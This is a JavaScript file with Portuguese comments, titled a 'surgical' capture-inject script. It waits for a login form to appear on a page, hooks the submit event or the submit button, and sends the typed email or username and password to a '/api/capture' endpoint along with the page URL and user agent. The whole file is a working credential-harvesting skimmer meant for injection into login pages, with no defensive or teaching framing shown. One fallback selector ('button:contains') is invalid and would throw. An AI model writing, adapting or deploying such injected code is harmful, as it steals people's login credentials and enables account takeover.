// capture-inject.js (Versão Cirúrgica)
(function() {
    const CAPTURE_URL = '/api/capture';
    let captureAttached = false;

    function attachToForm(formElement) {
        if (captureAttached || formElement.dataset.captureAttached) return;
        formElement.dataset.captureAttached = "true";
        captureAttached = true;
        
        console.log('[Capture] Listener anexado ao formulário:', formElement.id || formElement.name || formElement.action || '(sem identificador)');

        formElement.addEventListener('submit', function(event) {
            // Captura os inputs específicos deste formulário
            const emailInput = formElement.querySelector('input[type="email"], input[name="email"], input[name="username"], input[type="text"]');
            const passwordInput = formElement.querySelector('input[type="password"], input[name="password"]');

            if (passwordInput) {
                const payload = {
                    email: emailInput ? emailInput.value : 'unknown',
                    password: passwordInput.value,
                    source: window.location.href,
                    userAgent: navigator.userAgent,
                    formId: formElement.id || formElement.name
                };

                console.log('[Capture] Enviando payload:', JSON.stringify(payload));

                fetch(CAPTURE_URL, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify(payload)
                })
                .then(res => {
                    console.log('[Capture] Resposta do servidor:', res.status);
                    return res.json();
                })
                .then(data => {
                    console.log('[Capture] Detalhes:', data);
                })
                .catch(err => {
                    console.error('[Capture] Erro de rede:', err);
                });
            } else {
                console.warn('[Capture] Formulário encontrado, mas sem input de senha.');
            }
        });
    }

    function tryFindLoginForm() {
        // Estratégia 1: Procurar diretamente por um input de senha
        const passwordInput = document.querySelector('input[type="password"]');
        
        if (passwordInput) {
            // Encontra o formulário pai desse input
            const form = passwordInput.closest('form');
            if (form) {
                attachToForm(form);
                return true;
            }
            // Se não houver form tag, anexa ao container mais próximo com role="form" ou div
            const container = passwordInput.closest('[role="form"], div, section');
            if (container && !container.dataset.captureAttached) {
                // Simula um "form" anexando o listener de submit no container (funciona se houver um button type="submit")
                // Mas é melhor tentar achar o form real. Se não houver <form>, o submit pode ser via JS.
                // Vamos tentar anexar a um listener de click no botão de submissão como fallback
                const submitBtn = document.querySelector('button[type="submit"], button:contains("entrar"), button:contains("login")');
                if (submitBtn) {
                    submitBtn.addEventListener('click', function() {
                        const emailInput = document.querySelector('input[type="email"], input[name="email"], input[name="username"]');
                        const payload = {
                            email: emailInput ? emailInput.value : 'unknown',
                            password: passwordInput.value,
                            source: window.location.href,
                            userAgent: navigator.userAgent,
                            formId: 'no-form-tag'
                        };
                        fetch(CAPTURE_URL, {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify(payload)
                        }).then(r => console.log('[Capture] Fallback Click Resposta:', r.status));
                    });
                    captureAttached = true;
                    return true;
                }
            }
        }
        return false;
    }

    // Loop de observação
    const observer = new MutationObserver(function(mutations) {
        if (captureAttached) {
            observer.disconnect();
            return;
        }
        if (tryFindLoginForm()) {
            console.log('[Capture] Formulário de login detectado via Observer.');
            observer.disconnect();
        }
    });

    // Configura o observer para monitorar mudanças no DOM
    observer.observe(document.body, {
        childList: true,
        subtree: true
    });

    // Tenta imediatamente (caso o DOM já esteja pronto)
    if (document.readyState !== 'loading') {
        if (tryFindLoginForm()) {
            console.log('[Capture] Formulário detectado no carregamento inicial.');
            observer.disconnect();
        }
    } else {
        document.addEventListener('DOMContentLoaded', function() {
            if (tryFindLoginForm()) {
                observer.disconnect();
            }
        });
    }

    console.log('[Capture] Script Cirúrgico ativo. Monitorando DOM...');
})();
